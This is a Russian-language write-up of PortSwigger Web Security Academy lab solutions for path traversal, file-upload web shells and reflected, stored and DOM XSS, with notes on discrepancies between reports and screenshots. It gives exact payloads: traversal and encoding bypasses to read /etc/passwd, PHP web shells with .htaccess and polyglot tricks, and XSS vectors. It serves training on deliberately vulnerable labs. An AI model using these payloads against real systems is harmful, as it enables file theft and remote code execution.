2. Конец Блока 6 (`report2/image31.png`, дублируется как `report1/image88.png`): `19/61 Apprentice` (+9), `43/173 Practitioner` (+15), `6/39 Expert` (+5), всего 68 лабораторных (`24%`). По Блоку 6 это соответствует закрытию всех 9 `Apprentice`, 15 из 16 `Practitioner` (без `6.26`) и всех 5 `Expert` (включая `6.25`, которую автор добил уже после снятия скриншота `report2/image26.png` со статусом `Not solved`).
3. Финал `report3` / `report3_paid` (`report3_paid/image33.png`): общий прогресс доведен до `39%` (109 лабораторных), включая переснятые и закрытые `6.25` и `6.26`.

### Зафиксированные расхождения между отчетами, чатами и скриншотами
- **4.6**: отсутствует в переписке [ag_252c7dc1_main_walkthrough.md](./exported_chats/ag_252c7dc1_main_walkthrough.md), но точный запрос и результат `200 OK` восстановлены по скриншоту `report1/image43.png` (ранняя шпаргалка по методу `%00.png`/`%00.jpg` также присутствовала в [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md)).
- **5.2 и 5.3**: в оглавлении `report1` (`[p69]`-`[p70]`) и переписке `part_1.md` (`[217]`-`[220]`) пункт `5.2` указан как обход каталога (`path traversal`), а `5.3` как подмена `Content-Type`. В основном тексте и скриншотах `report1` они поменяны местами: под `5.2` (`[p270]`-`[p275]`, `image46.png`-`image48.png`) приведена подмена `Content-Type` (совпадает с официальным порядком PortSwigger), а под `5.3` (`[p276]`-`[p279]`, `image49.png`) - загрузка на уровень выше через `filename`.
- **5.4**: в тексте `report1` (`[p281]`) указаны искаженные имена `.hitachi` и `.php`, тогда как скриншоты `image50.png`-`image52.png` и чат `part_1.md` подтверждают загрузку `.htaccess` с `AddType application/x-httpd-php .xyz` и файла `1234.xyz`.
- **5.7**: на скриншоте `report1/image57.png` видна вкладка `POST /my-account/avatar` с ответом `403 Forbidden` (при параллельной отправке группы в Burp Repeater), а фактическое получение секрета выполнил скрипт `race.py` из корня проекта.
- **6.1-6.30 в `report1` и `report2`**: в `Word`-тексте многих пунктов Блока 6 угловые скобки `<...>` были потеряны при вставке или экспорте. Точные векторы восстановлены по `252c7dc1_parts/part_2.md`, [ag_76a7cc57_xss_js_string_and_angular.md](./exported_chats/ag_76a7cc57_xss_js_string_and_angular.md), [ag_b2e2ed0b_dom_xss_jquery.md](./exported_chats/ag_b2e2ed0b_dom_xss_jquery.md), [codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md](./exported_chats/codex_2026-11-11_01a1cbb6_xss_style_and_6_24.md) и [codex_2026-11-13_01a1d636_xss_6_24_6_25.md](./exported_chats/codex_2026-11-13_01a1d636_xss_6_24_6_25.md). История разделения отчетов с `6.1` и исправления дубликата нумерации `6.3` зафиксирована в [codex_2026-11-14_01a1d6f9_split_reports.md](./exported_chats/codex_2026-11-14_01a1d6f9_split_reports.md).
- **6.3**: в `report1` и `report2` отсутствует отдельный скриншот баннера `Solved` для `6.3` (в `report1` перед `image61.png` стоит ошибочный заголовок `6.3`, хотя на `image61.png` и `report2/image4.png` изображена лабораторная `6.4`).
- **6.25**: в `report2/image26.png` зафиксировано локальное всплывающее окно при статусе `LAB Not solved` и пометка `Не засчитывается`, однако счетчик `Expert` в `report2/image31.png` уже включает все 5 `Expert`-задач XSS, а в `part_3.md` (запись `[728]` от 2026-12-03) стенд уже открывался со статусом `Solved`. Повторно пройдена и задокументирована в `report3` / `report3_paid` (`image27.png`).
- **6.26**: пропущена в `report1` и `report2` с пометкой `Платно` (требовался Burp Collaborator из Burp Suite Professional). Решена 2026-12-05 после оформления подписки Pro (`part_4.md`), отражена в `report3` / `report3_paid` (`image28.png`).
- **6.29**: в основном тексте `report1` (`[p422]`-`[p424]`) и `report2` (`[p196]`-`[p198]`) автор по ошибке вставил дубликат описания от `6.27` (перехват паролей). При этом оглавление `report2` (`[p57]`) и скриншот `report2/image29.png` (`report1/image86.png`) однозначно относятся к `Reflected XSS protected by very strict CSP, with dangling markup attack`.
- **Отсутствующие ссылки в [artifact_portswigger_all_topics_and_labs.md](./exported_chats/artifact_portswigger_all_topics_and_labs.md)**: пустые ссылки `[]()` из каталога полностью восстановлены по URL `referrer=` из `part_2.md` (`6.3`, `6.4`, `6.5`, `6.6`, `6.13`, `6.27`) и официальной структуре раздела XSS Web Security Academy (`6.16`, `6.20`, `6.22`).

---

## Блок 4. Обход путей к файлам (Directory / Path Traversal)

Раздел курса: [Path traversal](https://portswigger.net/web-security/file-path-traversal)

### 4.1 Обход пути к файлу, базовый случай
- **Официальное название и сложность:** `File path traversal, simple case` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-simple
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` с `/etc/passwd` в Burp Repeater).
- **Суть уязвимости и цель:** Приложение подгружает изображения товаров через GET-параметр `filename`, передавая его напрямую в файловую операцию чтения без фильтрации последовательностей выхода из каталога. Цель - прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. По отчетам/чату (`part_1.md` `[202]`): обнаружен запрос `GET /image?filename=1.jpg`; прямая подстановка `/etc/passwd` результата не дала.
  2. Точка входа: `GET /image?filename=...` на стенде `0a7e009c037ba6da82d916a100fd005e.web-security-academy.net`.
  3. Payload:
     ```http
     GET /image?filename=../../../etc/passwd HTTP/2
     ```
  4. Наблюдаемый результат (`report1/image38.png`): сервер вернул `HTTP/2 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 2316` с содержимым `/etc/passwd` (`root:x:0:0:root:/root:/bin/bash`, `peter`, `carlos`, `user`, `elmer`, `academy`).
- **Источники:** `report1` (`[p61]`, `[p242]`-`[p244]`), скриншот `report1/image38.png`, чат `252c7dc1_parts/part_1.md` (`[199]`, `[202]`).

### 4.2 Обход пути с блокировкой последовательностей через абсолютный путь
- **Официальное название и сложность:** `File path traversal, traversal sequences blocked with absolute path bypass` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` в Burp Repeater).
- **Суть уязвимости и цель:** Приложение блокирует относительные последовательности `../`, но передает имя файла в системную функцию чтения от корневого пути, если строка начинается с `/`. Цель - прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /image?filename=...` на стенде `0abb0058031d8dcb8453d28e005000b1.web-security-academy.net`.
  2. Payload:
     ```http
     GET /image?filename=/etc/passwd HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image39.png`): ответ `HTTP/2 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 2316` с содержимым `/etc/passwd`.
- **Источники:** `report1` (`[p62]`, `[p246]`-`[p248]`), скриншот `report1/image39.png`, чат `252c7dc1_parts/part_1.md` (`[203]`-`[204]`).

### 4.3 Обход пути с нерекурсивным удалением последовательностей
- **Официальное название и сложность:** `File path traversal, traversal sequences stripped non-recursively` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` в Burp Repeater).
- **Суть уязвимости и цель:** Фильтр однократно вырезает подстроку `../` без повторной проверки полученной строки. Вложенная конструкция `....//` после удаления внутреннего `../` складывается обратно в `../`. Цель - прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /image?filename=...` на стенде `0ac700c403fd99ea80448a2c003000b6.web-security-academy.net`.
  2. Payload (в тексте `report1` `[p251]` автозамена превратила четыре точки в многоточие `….//`, реальный запрос виден на `image40.png` и в `part_1.md` `[206]`):
     ```http
     GET /image?filename=....//....//....//etc/passwd HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image40.png`): ответ `HTTP/2 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 2316` с содержимым `/etc/passwd`.
- **Источники:** `report1` (`[p63]`, `[p250]`-`[p252]`), скриншот `report1/image40.png`, чат `252c7dc1_parts/part_1.md` (`[205]`-`[206]`).

### 4.4 Обход пути с использованием избыточного двойного URL-декодирования
- **Официальное название и сложность:** `File path traversal, traversal sequences stripped with superfluous URL-decode` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` в Burp Repeater).
- **Суть уязвимости и цель:** Фильтр блокирует последовательности обхода после первого URL-декодирования на веб-сервере, но до повторного URL-декодирования внутри самого приложения. Кодирование символа `%` как `%25` (`%252f` вместо `%2f` или `/`) скрывает `../` от проверки и раскрывается перед чтением файла. Цель - прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /image?filename=...` на стенде `0a72009e04faf28180c2ee1f0008006a.web-security-academy.net`.
  2. Payload (восстановлен по `report1/image41.png`, так как в тексте `report1` `[p255]` строка опущена):
     ```http
     GET /image?filename=..%252f..%252f..%252fetc/passwd HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image41.png`): ответ `HTTP/2 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 2316` с содержимым `/etc/passwd`.
- **Источники:** `report1` (`[p64]`, `[p254]`-`[p256]`), скриншот `report1/image41.png`, чат `252c7dc1_parts/part_1.md` (`[207]`-`[208]`).

### 4.5 Обход пути с валидацией начала пути к файлу
- **Официальное название и сложность:** `File path traversal, validation of start of path` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` в Burp Repeater).
- **Суть уязвимости и цель:** Приложение принимает полный путь в параметре `filename` и проверяет только наличие ожидаемого префикса базового каталога `/var/www/images/`. Цель - сохранить префикс, выйти вверх через `../../../` и прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /image?filename=...` на стенде `0a8a00fa032989f183ab420300ed00ac.web-security-academy.net`.
  2. Payload:
     ```http
     GET /image?filename=/var/www/images/../../../etc/passwd HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image42.png`): ответ `HTTP/2 200 OK`, `Content-Type: image/jpeg`, `Content-Length: 2316` с содержимым `/etc/passwd`.
- **Источники:** `report1` (`[p65]`, `[p258]`-`[p260]`), скриншот `report1/image42.png`, чат `252c7dc1_parts/part_1.md` (`[209]`-`[210]`).

### 4.6 Обход пути с валидацией расширения через нулевой байт
- **Официальное название и сложность:** `File path traversal, validation of file extension with null byte bypass` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass
- **Статус:** Решена в `report1` (`Solved`, подтверждено ответом `200 OK` в Burp Repeater).
- **Суть уязвимости и цель:** Приложение проверяет, что значение параметра `filename` заканчивается разрешенным расширением изображения (`.png`), но при передаче пути на уровень файловой системы байт `%00` завершает строку, отбрасывая фиктивное расширение. Цель - прочитать `/etc/passwd`.
- **Решение и точный Payload:**
  1. Точка входа: `GET /image?filename=...` на стенде `0af2007b0398091482a5205a00780046.web-security-academy.net`.
  2. Payload (в чате `252c7dc1` эта задача не фиксировалась, точный запрос взят со скриншота `report1/image43.png`):
     ```http
     GET /image?filename=../../../etc/passwd%00.png HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image43.png`): ответ `HTTP/2 200 OK`, `Content-Type: image/png`, `Content-Length: 2316` с содержимым `/etc/passwd`.
- **Источники:** `report1` (`[p66]`, `[p261]`-`[p263]`), скриншот `report1/image43.png`; справочный разбор методики от 2026-09-27 - [ag_3d5f5385_info_disclosure_guide.md](./exported_chats/ag_3d5f5385_info_disclosure_guide.md) (также см. `PORTSWIGGER_BLOCK_1_GUIDE.md` для Блоков 4-5, пункты `4.1`-`4.6` и `5.1`-`5.6`).

---

## Блок 5. Уязвимости загрузки файлов (File Upload Vulnerabilities)

Раздел курса: [File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
Учетные данные во всех заданиях Блока 5: `wiener:peter`. Целевой файл: `/home/carlos/secret`.

### 5.1 Выполнение кода через прямую загрузку серверного скрипта
- **Официальное название и сложность:** `Remote code execution via web shell upload` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload
- **Статус:** Решена в `report1` (`Solved`).
- **Суть уязвимости и цель:** Функция загрузки аватара профиля (`POST /my-account/avatar`) не проверяет тип, расширение и содержимое загружаемых файлов, сохраняя их в публично доступный каталог `/files/avatars/`, где включен интерпретатор PHP. Цель - загрузить PHP-скрипт и сдать содержимое `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. На диске создан файл `1234.php` (`report1/image44.png`) со строкой:
     ```php
     <?php echo file_get_contents('/home/carlos/secret'); ?>
     ```
  2. Файл загружен через форму аватара в аккаунте `wiener` (`POST /my-account/avatar`) на стенде `0a1900c903affa3e8094714700a000c8.web-security-academy.net`.
  3. Вызов загруженного скрипта в Burp Repeater (`report1/image45.png`):
     ```http
     GET /files/avatars/1234.php HTTP/2
     ```
  4. Наблюдаемый результат: сервер вернул `HTTP/2 200 OK` с 32-символьным секретом `c39EvbTltH9iPDtItMV53yBxTN4swBx2`, после отправки через `Submit solution` задание зачтено.
- **Источники:** `report1` (`[p68]`, `[p266]`-`[p268]`), скриншоты `report1/image44.png`, `report1/image45.png`, чат `252c7dc1_parts/part_1.md` (`[211]`-`[214]`), локальный файл `1234.php`.

### 5.2 Обход ограничений загрузки через подмену заголовка Content-Type (в оглавлении report1 переставлена с 5.3)
- **Официальное название и сложность:** `Web shell upload via Content-Type restriction bypass` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass
- **Статус:** Решена в `report1` (`Solved`).
- **Примечание о нумерации:** В официальном порядке PortSwigger и в основном тексте/скриншотах `report1` (`[p270]`-`[p275]`, `image46.png`-`image48.png`) под `5.2` идет обход по `Content-Type`. В оглавлении `report1` (`[p69]`-`[p70]`) и в переписке `part_1.md` (`[217]`-`[220]`) номера `5.2` и `5.3` переставлены местами.
- **Суть уязвимости и цель:** Сервер проверяет допустимость загружаемого файла исключительно по заголовку `Content-Type` внутри multipart-части запроса, доверяя переданному клиентом значению (`image/jpeg` или `image/png`) и не проверяя расширение `.php`. Цель - загрузить PHP-скрипт и извлечь `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. На стенде `0a5e00b50441db6b80b83ffc0089000e.web-security-academy.net` запрос `POST /my-account/avatar` перехвачен в Burp Repeater (`report1/image46.png`).
  2. В multipart-части для файла `filename="1234.php"` изменен заголовок на `Content-Type: image/jpeg`:
     ```http
     Content-Disposition: form-data; name="avatar"; filename="1234.php"
     Content-Type: image/jpeg

     <?php echo file_get_contents('/home/carlos/secret'); ?>
     ```
  3. Сервер принял файл (`HTTP/2 200 OK`, `The file avatars/1234.php has been uploaded.`).
  4. Выполнение (`report1/image48.png`):
     ```http
     GET /files/avatars/1234.php HTTP/2
     ```
  5. Наблюдаемый результат: сервер вернул `HTTP/2 200 OK` и секрет `qLNzsZluQmlKaZltZzi20IfcdwWJYwGG`. (`report1/image47.png` - юмористическая картинка-вставка между запросами).
- **Источники:** `report1` (`[p70]` в оглавлении, `[p270]`-`[p275]` в тексте), скриншоты `report1/image46.png`, `report1/image47.png`, `report1/image48.png`, чат `252c7dc1_parts/part_1.md` (`[219]`-`[220]`).

### 5.3 Загрузка скрипта с обходом каталога через заголовок filename (в оглавлении report1 указана как 5.2)
- **Официальное название и сложность:** `Web shell upload via path traversal` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal
- **Статус:** Решена в `report1` (`Solved`).
- **Примечание о нумерации:** В тексте и скриншоте `report1` (`[p276]`-`[p279]`, `image49.png`) эта задача стоит под `5.3`, что совпадает с официальным порядком PortSwigger; в оглавлении `report1` (`[p69]`) и чате `part_1.md` (`[218]`) она была записана под `5.2`.
- **Суть уязвимости и цель:** Веб-сервер настроен так, что в каталоге `/files/avatars/` PHP-скрипты не выполняются (отдаются как текст), но параметр `filename` в заголовке `Content-Disposition` уязвим к обходу каталога при URL-кодировании слеша (`..%2f`), что позволяет записать файл уровнем выше в `/files/`. Цель - выполнить PHP и прочитать `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. По чату `part_1.md` (`[218]`): в запросе `POST /my-account/avatar` значение `filename` изменено на `..%2f1234.php` (в чате приводился шаблон `..%2ftest.php`, на скриншоте `image49.png` файл назван `1234.php`) с телом `<?php echo file_get_contents('/home/carlos/secret'); ?>`.
  2. Выполнение скрипта уровнем выше на стенде `0ac100fc0370ebd6812d5385006e00ab.web-security-academy.net` (`report1/image49.png`):
     ```http
     GET /files/1234.php HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image49.png`): `HTTP/2 200 OK`, получен секрет `sQFMQKvpEAUEZMSQDItuAl3HFwCiCfoV`.
- **Источники:** `report1` (`[p69]` в оглавлении, `[p276]`-`[p279]` в тексте), скриншот `report1/image49.png`, чат `252c7dc1_parts/part_1.md` (`[217]`-`[218]`).

### 5.4 Обход черного списка расширений через конфигурационный файл сервера
- **Официальное название и сложность:** `Web shell upload via extension blacklist bypass` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass
- **Статус:** Решена в `report1` (`Solved`).
- **Суть уязвимости и цель:** Сервер Apache блокирует загрузку файлов с опасными расширениями (`.php` и др.) по черному списку, но разрешает загрузку файла `.htaccess`. Это позволяет переопределить обработчик MIME в каталоге `/files/avatars/` для произвольного незапрещенного расширения. Цель - загрузить конфигурацию и скрипт, извлечь `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. На стенде `0a9800f504c0c69480e8ad2f002c0071.web-security-academy.net` первым запросом `POST /my-account/avatar` загружен конфигурационный файл (`report1/image50.png`; в тексте `report1` `[p281]` ошибочно напечатано `.hitachi` и `.php`):
     ```http
     Content-Disposition: form-data; name="avatar"; filename=".htaccess"
     Content-Type: text/plain

     AddType application/x-httpd-php .xyz
     ```
     Ответ: `HTTP/2 200 OK`, `The file avatars/.htaccess has been uploaded.`.
  2. Вторым запросом `POST /my-account/avatar` загружен PHP-скрипт с новым расширением `.xyz` (`report1/image51.png`):
     ```http
     Content-Disposition: form-data; name="avatar"; filename="1234.xyz"
     Content-Type: image/jpeg

     <?php echo file_get_contents('/home/carlos/secret'); ?>
     ```
     Ответ: `HTTP/2 200 OK`, `The file avatars/1234.xyz has been uploaded.`.
  3. Вызов скрипта (`report1/image52.png`):
     ```http
     GET /files/avatars/1234.xyz HTTP/2
     ```
  4. Наблюдаемый результат: `HTTP/2 200 OK`, получен секрет `LltvhfzUze2rlpEzi2whMZqFIhC8l0tC`.
- **Источники:** `report1` (`[p71]`, `[p280]`-`[p287]`), скриншоты `report1/image50.png`, `report1/image51.png`, `report1/image52.png`, чат `252c7dc1_parts/part_1.md` (`[221]`-`[226]`).

### 5.5 Обход проверки расширения файла с использованием нулевого байта
- **Официальное название и сложность:** `Web shell upload via obfuscated file extension` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension
- **Статус:** Решена в `report1` (`Solved`).
- **Суть уязвимости и цель:** Проверка расширения требует, чтобы имя файла заканчивалось на `.jpg` или `.png`, однако функция записи на диск интерпретирует URL-декодированный нулевой байт `%00` как конец строки и сохраняет файл с усеченным именем. Цель - загрузить PHP-код и прочитать `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. По чату `part_1.md` (`[236]`) и скриншоту `report1/image53.png`: сформирован файл/запрос с именем `1234.php%00.jpg`, типом `Content-Type: image/jpeg` и содержимым `<?php echo file_get_contents('/home/carlos/secret'); ?>` в `POST /my-account/avatar`.
  2. Выполнение на стенде `0a2500c1030c47fc800053b400070044.web-security-academy.net` (`report1/image54.png`):
     ```http
     GET /files/avatars/1234.php HTTP/2
     ```
  3. Наблюдаемый результат (`report1/image54.png`): `HTTP/2 200 OK`, получен секрет `bZ3drXh0j8CBnXIxYEgNx6eiuIJBPDeT`.
- **Источники:** `report1` (`[p72]`, `[p289]`-`[p292]`), скриншоты `report1/image53.png`, `report1/image54.png`, чат `252c7dc1_parts/part_1.md` (`[227]`-`[236]`).

### 5.6 Выполнение кода через загрузку полиглот-файла с метаданными
- **Официальное название и сложность:** `Remote code execution via polyglot web shell upload` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload
- **Статус:** Решена в `report1` (`Solved`).
- **Суть уязвимости и цель:** Приложение проверяет реальное содержимое файла с помощью библиотеки обработки изображений, отклоняя чистые текстовые PHP-файлы. Использование полиглот-JPEG, у которого PHP-код размещен в сегменте комментария `COM` (`0xFF 0xFE`), проходит проверку сигнатуры картинки и выполняется интерпретатором PHP при сохранении с расширением `.php`. Цель - прочитать `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. На Windows отсутствовала утилита `exiftool` (попытка запуска зафиксирована в `part_1.md` `[241]`), поэтому полиглот собран скриптом `make_polyglot.py` : скрипт декодирует валидный 1x1 JPEG (`raw_jpeg`) и сразу после маркера SOI (`0xFF 0xD8`, `raw_jpeg[:2]`) вставляет маркер комментария `0xFF 0xFE`, 2-байтовую длину и полезную нагрузку `b'<?php echo file_get_contents("/home/carlos/secret"); ?>'`, сохраняя результат в `polyglot.php`.
  2. На стенде `0a9400d4046af1f482cf8d6a009800ed.web-security-academy.net` файл загружен через `POST /my-account/avatar` с `filename="1234.php"` и `Content-Type: image/jpeg` (`report1/image55.png`). Ответ: `HTTP/2 200 OK`, `The file avatars/1234.php has been uploaded.`.
  3. Вызов (`report1/image56.png`):
     ```http
     GET /files/avatars/1234.php HTTP/2
     ```
  4. Наблюдаемый результат (`report1/image56.png`): ответ `HTTP/2 200 OK` (`Content-Length: 170`), среди бинарных байтов JPEG выведен секрет `vUhlhnXcAjreZxMwpT6z000PioYQaqPk`.
- **Источники:** `report1` (`[p73]`, `[p293]`-`[p301]`), скриншоты `report1/image55.png`, `report1/image56.png`, скрипт make_polyglot.py, чат `252c7dc1_parts/part_1.md` (`[237]`-`[242]`).

### 5.7 Выполнение кода через эксплуатацию состояния гонки при проверке файла
- **Официальное название и сложность:** `Web shell upload via race condition` (`EXPERT`)
- **URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition
- **Статус:** Решена в `report1` (`Solved`, подтверждено прогрессом `1 of 39 Expert` на `report1/image58.png`).
- **Суть уязвимости и цель:** Серверный код (`part_1.md` `[243]`) сначала сохраняет загруженный файл в публичную папку `avatars/` через `move_uploaded_file($_FILES["avatar"]["tmp_name"], $target_file)`, а затем вызывает `checkViruses($target_file)` и `checkFileType($target_file)` и только при провале удаляет его через `unlink($target_file)`. Пока идет проверка, файл несколько миллисекунд доступен по HTTP для выполнения PHP. Цель - перехватить `/home/carlos/secret`.
- **Решение и точный Payload:**
  1. Попытка поймать окно в Burp Repeater через `Send group (parallel)` (`report1/image57.png`) зафиксировала ответ `403 Forbidden` (`Sorry, only JPG & PNG files are allowed`) на вкладке `POST /my-account/avatar` (кроме того, на скриншоте в заголовке и теле POST-запроса использовались разные boundary).
  2. Параллельная атака выполнена скриптом `race.py`  против стенда `0a2f00b40447650c80bf8f9200cd0018.web-security-academy.net` (с авторизационной cookie и `csrf=WCTxlljQExXe6HnpuGOjvmnWNWxekwby`):
     - 1 поток `uploader` отправляет `POST /my-account/avatar` с `filename="1234.php"`, `Content-Type: image/jpeg` и кодом `<?php echo file_get_contents("/home/carlos/secret"); ?>`;
     - 5 потоков `getter` (по 15 запросов с паузой `0.01` с) опрашивают `GET /files/avatars/1234.php`.
  3. Наблюдаемый результат (`part_1.md` `[253]`, `[259]`): один из GET-потоков успел до `unlink` и получил `200 OK` с секретом `SwEWNfKfhpqzZhiqUeZ7UYLvlVGQBZzv`. После отправки строки в `Submit solution` статус на дашборде `report1/image58.png` обновился до `1 of 39 Expert`.
- **Источники:** `report1` (`[p74]`, `[p303]`-`[p308]`), скриншоты `report1/image57.png`, `report1/image58.png`, скрипт race.py, чат `252c7dc1_parts/part_1.md` (`[243]`-`[256]`) и `part_2.md` (`[257]`-`[262]`).

---

## Блок 6. Межсайтовый скриптинг (Cross-site Scripting / XSS)

Раздел курса: [Cross-site scripting (XSS)](https://portswigger.net/web-security/cross-site-scripting)

### 6.1 Отражённый XSS в HTML без кодирования
- **Официальное название и сложность:** `Reflected XSS into HTML context with nothing encoded` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded
- **Статус:** Решена в `report2` (и поздней копии `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поисковый параметр `search` отражается внутри HTML-разметки (`<h1>`) без HTML-кодирования спецсимволов. Цель - выполнить `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: форма поиска / `GET /?search=...`.
  2. Payload (в тексте отчета тег опущен при редактировании; точная строка из `part_2.md` `[265]`-`[266]` и `ag_680d7a3a` `[18]`):
     ```html
     <script>alert(1)</script>
     ```
  3. Наблюдаемый результат (`report2/image2.png`, `report1/image59.png`): баннер `Congratulations, you solved the lab!`. (`report2/image1.png` фиксирует стартовый дашборд блока: `10/61 Apprentice`, `28/173 Practitioner`, `1/39 Expert`, `14%`).
- **Источники:** `report2` (`[p29]`, `[p83]`-`[p86]`), `report1` (`[p309]`-`[p312]`), скриншоты `report2/image1.png`, `report2/image2.png`, чаты `252c7dc1_parts/part_2.md` (`[265]`-`[266]`) и [ag_680d7a3a_xss_html_context.md](./exported_chats/ag_680d7a3a_xss_html_context.md).

### 6.2 Хранимый XSS в HTML без кодирования
- **Официальное название и сложность:** `Stored XSS into HTML context with nothing encoded` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Текст комментария в блоге сохраняется в базу и выводится на странице поста без экранирования HTML. Цель - вызвать `alert()` при просмотре поста.
- **Решение и точный Payload:**
  1. Точка входа: поле `comment` формы `POST /post/comment`.
  2. Payload (точный текст из `part_2.md` `[267]`-`[268]`):
     ```html
     <script>alert(1)</script>
     ```
  3. Наблюдаемый результат (`report2/image3.png`, `report1/image60.png`): при возврате на страницу поста скрипт выполнился, баннер `LAB Solved`.
- **Источники:** `report2` (`[p30]`, `[p87]`-`[p89]`), `report1` (`[p313]`-`[p315]`), скриншот `report2/image3.png`, чат `252c7dc1_parts/part_2.md` (`[267]`-`[268]`).

### 6.3 DOM XSS через document.write и location.search
- **Официальное название и сложность:** `DOM XSS in document.write sink using source location.search` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink
- **Статус:** Решена по тексту `report2` (и `report1`) и переписке `part_2.md`; отдельный скриншот в отчете отсутствует.
- **Суть уязвимости и цель:** Клиентский скрипт читает `location.search` и вставляет строку поиска через `document.write` внутрь атрибута `src` тега отслеживающего изображения `<img>`. Цель - закрыть атрибут и тег, затем вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска (`location.search`).
  2. Payload (в тексте отчета сохранился фрагмент `">`, полная строка из `part_2.md` `[271]`-`[272]`):
     ```html
     "><svg onload=alert(1)>
     ```
  3. Наблюдаемый результат: тег `<img>` закрывается досрочно, элемент `<svg>` при загрузке вызывает `alert(1)`. В `report1` под `[p319]` поставлен дублирующийся заголовок `6.3` со скриншотом `image61.png`, относящимся к `6.4`.
- **Источники:** `report2` (`[p31]`, `[p91]`-`[p92]`), `report1` (`[p317]`-`[p318]`), чат `252c7dc1_parts/part_2.md` (`[271]`-`[272]`).

### 6.4 DOM XSS через document.write внутри select
- **Официальное название и сложность:** `DOM XSS in document.write sink using source location.search inside a select element` (`PRACTITIONER`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Скрипт проверки остатков товара извлекает параметр `storeId` из `location.search` и через `document.write` формирует `<option>` внутри тега `<select>`. Цель - выйти из элемента `<select>` и вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: URL-параметр `storeId` на странице товара `/product?productId=1&storeId=...`.
  2. Payload (в отчете сохранился фрагмент `">`, полная строка из `part_2.md` `[273]`-`[278]`):
     ```html
     "></select><img src=1 onerror=alert(1)>
     ```
  3. Наблюдаемый результат (`report2/image4.png`, `report1/image61.png`): закрытие `<select>` и ошибка загрузки `<img src=1>` вызывают `alert(1)`, баннер `LAB Solved`.
- **Источники:** `report2` (`[p32]`, `[p93]`-`[p96]`), `report1` (`[p319]`-`[p322]`), скриншот `report2/image4.png`, чат `252c7dc1_parts/part_2.md` (`[273]`-`[278]`).

### 6.5 DOM XSS через innerHTML и location.search
- **Официальное название и сложность:** `DOM XSS in innerHTML sink using source location.search` (`APPRENTICE`)
- **URL:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink
- **Статус:** Решена в `report2` (и `report1`) - `Solved`.
- **Суть уязвимости и цель:** Поиск по блогу помещает значение из `location.search` в DOM через `innerHTML`, где теги `<script>` браузером не исполняются, но обработчики событий на других элементах работают. Цель - вызвать `alert()`.
- **Решение и точный Payload:**
  1. Точка входа: строка поиска блога (`location.search`).
  2. Payload (в отчете тег опущен при вставке; точная строка из `part_2.md` `[279]`-`[280]`):
     ```html
     <img src=1 onerror=alert(1)>
     ```
  3. Наблюдаемый результат (`report2/image5.png`, `report1/image62.png`): баннер `LAB Solved`.
